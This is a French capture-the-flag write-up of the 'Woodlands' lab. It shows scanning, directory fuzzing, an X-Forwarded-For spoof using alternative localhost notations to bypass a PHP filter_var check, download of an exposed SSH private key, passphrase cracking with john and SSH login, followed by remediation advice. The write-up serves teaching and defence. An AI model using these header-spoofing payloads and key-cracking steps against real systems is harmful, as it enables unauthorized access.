# Woodlands

- **Catégorie :** Web + Cracking
- **Difficulté :** hard (2000 pts)
- **Cible :** `10.10.0.26` (woodlands.epi) — thème du jeu de plateau *Root* (Marquise de Cat vs Woodland Alliance)
- **Objectif :** récupérer le `user.txt`

---

## Résumé de la chaîne d'exploitation

```
Nmap → SSH (22) + HTTP (80) qui redirige vers woodlands.epi
  └─> Ajout /etc/hosts + énumération web (gobuster)
        └─> Fichiers découverts : index.php, join.php (302→index.php), /root et /alliance (images 2.8 Mo)
              └─> join.php pose un état de session puis redirige → index.php change de message
                    ├─ Sans header spécial   → "Good try marquise, but not on my watch, this page is for locals only!"
                    ├─ X-Forwarded-For: 127.0.0.1 (exact) → "Proove it, bypass this simple test!"
                    └─ X-Forwarded-For: 127.1 (IP invalide) → PAS de redirection, la page « Alliance Safehouse » s'affiche 🎯
                          └─> Sur cette page : lien `?download=rsa` → clé SSH ed25519 chiffrée
                                └─> John + wordlist thématique Root → passphrase = `rebels`
                                      └─> Content-Disposition du download leake : `marquise_backdoor_rsa`
                                            └─> SSH marquise@10.10.0.26 → user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Résolution DNS locale (`/etc/hosts`) pour vhost imposé par redirection
- Fuzzing de répertoires (gobuster) et de vhosts
- Analyse d'état de session PHP (comparaison de réponses avec/sans cookie)
- Contournement de filtre IP via représentations alternatives (`filter_var` bypass)
- Fuite d'information via header `Content-Disposition`
- Craquage de passphrase SSH (john the ripper) avec wordlist thématique
- Reformatage de clé SSH via `cryptography` Python pour contourner un bug OpenSSL 3.6
- Authentification SSH par clé privée

## Outils utilisés

`nmap`, `curl`, `gobuster`, `ffuf`, `diff`, `binwalk`, `exiftool`, `john`, `ssh2john`, `python3` (module `cryptography`), `ssh`, `ssh-keygen`

---

## 1. Reconnaissance scan Nmap

```bash
nmap -sC -sV 10.10.0.26
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68
|_http-server-header: Apache/2.4.68 (Debian)
|_http-title: Did not follow redirect to http://woodlands.epi
```

**Analyse :** deux services standard. Le site HTTP renvoie une **redirection vers un nom d'hôte non résolvable** (`woodlands.epi`) — signe évident d'un **virtual host Apache** basé sur le header `Host`. Il faut ajouter cette entrée dans `/etc/hosts` sinon la reco web ne mène nulle part.

---

## 2. Configuration locale et première visite

```bash
echo "10.10.0.26 woodlands.epi" | sudo tee -a /etc/hosts
curl -I http://woodlands.epi/
```

```
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=...; path=/
Content-Type: text/html; charset=UTF-8
```

La page renvoyée affiche un thème *Root* (jeu de plateau) : « The Marquise de Cat has seized the forest » avec un unique bouton **Join the rebellion!** pointant vers `join.php`.

**Analyse :** application PHP avec sessions. Un seul lien visible — tout le reste doit être trouvé par énumération.

---

## 3. Énumération web

```bash
gobuster dir -u http://woodlands.epi/ \
  -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
```

```
index.php     (200)  [1173]
join.php      (302)  [0]   [--> index.php]
alliance      (200)  [2915315]
root          (200)  [2870583]
```

**Analyse :**
- `join.php` **redirige toujours** vers `index.php` (302, corps vide) → il agit probablement en coulisse (dépose une variable de session, puis redirige).
- `/root` et `/alliance` sont deux fichiers de ~2.8 Mo (`root.png` et `alliance.png`), servis sans extension — ils suivent la nomenclature des factions du jeu *Root*.

### 3.1 Fausse piste : stéganographie sur les images

```bash
wget http://woodlands.epi/root -O root.png
exiftool root.png ; binwalk root.png ; strings root.png | tail -50
```

Métadonnées GIMP standards, aucune donnée cachée, `binwalk` ne trouve rien d'exploitable.

> **Leçon :** les gros fichiers PNG sur les CTF font souvent croire à de la stégano — ici c'est un leurre. Toujours vérifier vite (`file`, `exiftool`, `binwalk`, `strings`) mais ne pas y perdre 2 h.

### 3.2 Fausse piste : fuzzing paramètres et vhosts

```bash
ffuf -u "http://woodlands.epi/join.php?FUZZ=test" \
  -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -fc 302 -mc all
```

Tous les paramètres testés → 302. Même chose pour les vhosts (`alliance.woodlands.epi`, `marquise…`, `eyrie…`) — tout renvoie 302 identique. → dead-ends.

---

## 4. Découverte du mécanisme de session

Puisque `join.php` redirige toujours, l'idée est de **capturer la session** posée par join.php, puis de visiter `index.php` avec ce même cookie pour voir si le contenu change.

```bash
curl -sc /tmp/cookies.txt http://woodlands.epi/join.php
curl -sb /tmp/cookies.txt http://woodlands.epi/index.php > /tmp/idx_session.html
diff /tmp/idx.html /tmp/idx_session.html
```

```diff
< <a href="join.php">Join the rebellion!</a>
---
> <p style="color:#8b3a2d;font-weight:bold;">
>   Good try marquise, but not on my watch, this page is for locals only!
> </p><a href="join.php">Join the rebellion!</a>
```

**Analyse :** `join.php` fait bien du travail invisible ! Il analyse quelque chose (probablement notre IP) et pose une variable de session `$_SESSION['message']` qu'`index.php` affiche. Le message parle de « locals only » → **filtre IP côté serveur**. Le mot « marquise » (l'ennemi) désigne l'attaquant externe.

**Technique :** analyse d'état de session PHP par diffing.

---

## 5. Identification du header IP filtré

L'app se base sur un header HTTP pour déterminer l'IP client. On teste les classiques :

```bash
for h in "X-Forwarded-For" "X-Real-IP" "X-Client-IP" "True-Client-IP" \
         "X-Originating-IP" "Forwarded" "CF-Connecting-IP"; do
  rm -f /tmp/c.txt
  curl -sc /tmp/c.txt -H "$h: 127.0.0.1" http://woodlands.epi/join.php > /dev/null
  echo "=== $h ==="
  curl -sb /tmp/c.txt http://woodlands.epi/index.php | grep -oE '<p style="color[^<]*</p>' | head -1
done 
```

```
=== X-Forwarded-For ===
<p style="color:#8b3a2d;font-weight:bold;">So... you pretend to be one of us, huh? Proove it, bypass this simple test!</p>
=== X-Real-IP === (et tous les autres)
<p style="color:#8b3a2d;font-weight:bold;">Good try marquise, but not on my watch, this page is for locals only!</p>
```

**Analyse :** seul `X-Forwarded-For` est lu par l'application. Avec la valeur exacte `127.0.0.1`, l'app **détecte le spoofing** et affiche un troisième message : « **Proove it, bypass this simple test!** ». Il existe donc une 4ᵉ branche « accès autorisé » à débloquer, mais pas avec `127.0.0.1` en clair.

**Technique :** identification du header traité par différentiation des réponses.

---

## 6. Bypass du filtre IP — clé de tout le challenge

On teste des **notations alternatives d'IP** — l'idée est que le code PHP fait probablement :

```php
$xff = $_SERVER['HTTP_X_FORWARDED_FOR'];
if (filter_var($xff, FILTER_VALIDATE_IP)) {          // seuls les IP « standard » sont validées
    if ($xff === '127.0.0.1') { /* spoof detected */ }
    else                       { /* marquise      */ }
} else {
    /* la variable de session n'est pas posée → page normale */
}
// puis un test séparé : si l'app décode l'IP autrement (ex. inet_pton, ip2long...) → welcome
```

Test batch :

```bash
for ip in "127.0.0.2" "127.1" "2130706433" "127.000.000.001" "0177.0.0.1" \
          "0" "0.0.0.0" "localhost" "::1" "::ffff:127.0.0.1"; do
  rm -f /tmp/c.txt
  curl -sc /tmp/c.txt -H "X-Forwarded-For: $ip" http://woodlands.epi/join.php > /dev/null
  MSG=$(curl -sb /tmp/c.txt http://woodlands.epi/index.php | grep -oE '<p style="color[^<]*</p>' | head -1)
  echo "[$ip] => $MSG"
done
```

En regardant en plus le comportement de **`join.php` lui-même** (et pas seulement `index.php`) :

```bash
for ip in "127.0.0.1" "127.1"; do
  echo "=== [$ip] ==="
  curl -sI -H "X-Forwarded-For: $ip" http://woodlands.epi/join.php | grep -i "^Location\|^HTTP"
done
```

```
=== [127.0.0.1] ===   HTTP/1.1 302 Found   Location: index.php
=== [127.1] ===       HTTP/1.1 200 OK      (aucun Location)
```

🎯 **Avec `X-Forwarded-For: 127.1`, `join.php` renvoie 200 OK directement — il n'y a PLUS de redirection.**

```bash
curl -s -H "X-Forwarded-For: 127.1" http://woodlands.epi/join.php
```

```html
<h1>Welcome, Recruit</h1>
<p>The Woodland Alliance has accepted your pledge.</p>
<p>Download <a href="?download=rsa">here your access</a> to the the enemy's headquarter.</p>
<p>The Marquise's rule ends here.</p>
```

**Explication de la faille :** `filter_var($ip, FILTER_VALIDATE_IP)` refuse `127.1` (ce n'est pas une IP valide en notation pointée-décimale). Le code entre alors dans un **chemin non prévu** où le check IP échoue silencieusement et où la page recrue s'affiche par défaut. Autres valeurs équivalentes qui marchent aussi : `127.0.1`, `2130706433`, `127.000.000.001`, `0177.0.0.1` — toutes rejetées par `FILTER_VALIDATE_IP` mais représentant `127.0.0.1` pour la plupart des parseurs IP historiques.

**Technique :** contournement d'un filtre applicatif via une valeur techniquement invalide qui contourne le validateur strict.

---

## 7. Récupération de la clé SSH

```bash
curl -s -H "X-Forwarded-For: 127.1" \
  "http://woodlands.epi/join.php?download=rsa" -o /tmp/id_rsa
cat /tmp/id_rsa
```

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGA...
-----END OPENSSH PRIVATE KEY-----
```

**Analyse :** le préambule Base64 (`aes256-ctr` + `bcrypt`) indique une **clé ed25519 chiffrée par passphrase**. Le fragment `c3NoLWVkMjU1MTk` (dans le corps) = `ssh-ed25519`.

Étape critique — **récupérer aussi les headers du download** :

```bash
curl -sI -H "X-Forwarded-For: 127.1" "http://woodlands.epi/join.php?download=rsa"
```

```
Content-Disposition: attachment; filename="marquise_backdoor_rsa"
Content-Length: 463
Content-Type: application/octet-stream
```

**Découverte majeure :** le fichier s'appelle **`marquise_backdoor_rsa`** — c'est une **backdoor pour le compte `marquise`**. Le username est donc `marquise`, pas `alliance` ou `rebels`. La fuite d'information vient du header `Content-Disposition`, souvent ignoré dans les analyses rapides.

**Technique :** analyse systématique des headers HTTP (inclure `curl -I` en réflexe).

---

## 8. Cassage de la passphrase de la clé

```bash
ssh2john /tmp/id_rsa > /tmp/id_rsa.hash
```

Rockyou serait trop lent (bcrypt cost=24 → ~14 hashs/s → 11 jours). On construit un **wordlist thématique** basée sur *Root* :

```bash
cat > /tmp/wl.txt << 'EOF'
alliance  Alliance  woodland  Woodland  marquise  Marquise  cat  Cat
recruit  Recruit  pledge  safehouse  rebellion  resistance  sympathy
supporter  officer  denizen  clearing  forest  faction  eyrie  vagabond
rebel  rebels  Rebels  Rebel  freedom  liberation  uprising  comrade
insurgent  partisan  guerrilla  Rebels!  rebels!  password  admin
EOF

# + variations avec suffixes 123, !, forever...
for w1 in alliance woodland resistance recruit rebel sympathy; do
  W1=$(echo "$w1" | sed 's/./\U&/')
  for w2 in 123 1 ! rebellion forever; do
    echo "$w1$w2"; echo "$W1$w2"
  done
done >> /tmp/wl.txt

sort -u /tmp/wl.txt > /tmp/wl_final.txt
john --wordlist=/tmp/wl_final.txt /tmp/id_rsa.hash
```

```
rebels           (/tmp/id_rsa)
1g 0:00:00:08 DONE  0.1113g/s
```

**Passphrase : `rebels`**

**Explication de la faille :** l'auteur a chiffré la clé avec un mot en rapport direct avec la thématique — c'est prévisible pour un CTF. Sans wordlist ciblée, rockyou aurait pris des jours car bcrypt-KDF avec 2⁶=64 tours (cost 24 dans john = 2^12 rounds) est intentionnellement lent.

**Technique :** wordlist thématique construite depuis les indices du challenge + john.

---

## 9. Contournement d'un bug OpenSSL 3.6 sur Kali récent

En essayant d'utiliser la clé :

```bash
ssh -i /tmp/id_rsa marquise@10.10.0.26
```

```
Load key "/tmp/id_rsa": error in libcrypto: unsupported
```

Kali 2026 embarque OpenSSL 3.6 qui refuse certaines combinaisons d'algorithmes utilisées dans les clés OpenSSH récentes. On reformate la clé via Python (`cryptography`) qui utilise sa propre implémentation crypto :

```bash
python3 << 'EOF'
from cryptography.hazmat.primitives.serialization import (
    load_ssh_private_key, NoEncryption, PrivateFormat, Encoding
)
with open("/tmp/id_rsa","rb") as f:
    k = load_ssh_private_key(f.read(), b"rebels")
pem = k.private_bytes(Encoding.PEM, PrivateFormat.OpenSSH, NoEncryption())
open("/tmp/id_rsa_clean","wb").write(pem)
EOF
chmod 600 /tmp/id_rsa_clean
```

La clé est maintenant **déchiffrée** (plus de passphrase) et **au format PEM/OpenSSH compatible**.

**Technique :** reformatage de clé via une lib crypto indépendante quand l'implémentation système est cassée.

---

## 10. Connexion SSH et récupération du flag

```bash
ssh -i /tmp/id_rsa_clean -o StrictHostKeyChecking=no marquise@10.10.0.26
```

```bash
id
hostname
ls -la
cat user.txt
```

```
uid=1000(marquise) gid=1000(marquise) groups=1000(marquise)
woodlands
-rw-r--r-- 1 marquise marquise ... user.txt
EPI{********}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Filtrage IP fragile via `filter_var`** : ne jamais faire confiance à un header client (`X-Forwarded-For` est modifiable) pour de l'autorisation. Si un reverse-proxy est en jeu, valider strictement `REMOTE_ADDR` du proxy ET normaliser l'IP via `inet_pton` avant comparaison. Pour un check localhost, comparer sur `REMOTE_ADDR` normalisé, pas sur XFF.
- **Route publique servant un fichier sensible** : `?download=rsa` renvoie une clé privée sur simple visite. Toute clé privée ne devrait jamais quitter le serveur — l'exposition via HTTP est une faille en soi. Auth forte + rate-limit + monitoring des téléchargements de fichiers sensibles.
- **`Content-Disposition` bavard** : le nom de fichier `marquise_backdoor_rsa` leake le username cible. Utiliser des noms neutres (`download.key`) et retirer l'attribut `filename` si non nécessaire.
- **Passphrase de clé faible et thématique** : `rebels` est cassable en 8 secondes avec un wordlist ciblé. Toute clé opérationnelle doit avoir une passphrase forte (>16 caractères aléatoires) ou être stockée dans un gestionnaire de secrets. Pour un compte d'accès distant, préférer un **certificat SSH** avec expiration courte.
- **Compte `marquise` accessible en SSH avec clé backdoor** : révoquer immédiatement la clé (retirer de `~/.ssh/authorized_keys`) et rotationner. Configurer `AllowUsers` dans `sshd_config` pour restreindre les logins et activer `PermitRootLogin no`. Alerter sur toute nouvelle clé ajoutée à `authorized_keys` (auditd, fail2ban+jail personnalisée).
- **Absence de rate-limit / bannissement HTTP** : le fuzzing paramétrique et le brute-force du header IP n'ont provoqué aucun blocage. Installer un WAF (ModSecurity + OWASP CRS) et rate-limiter les requêtes suspectes (mod_evasive côté Apache).

---
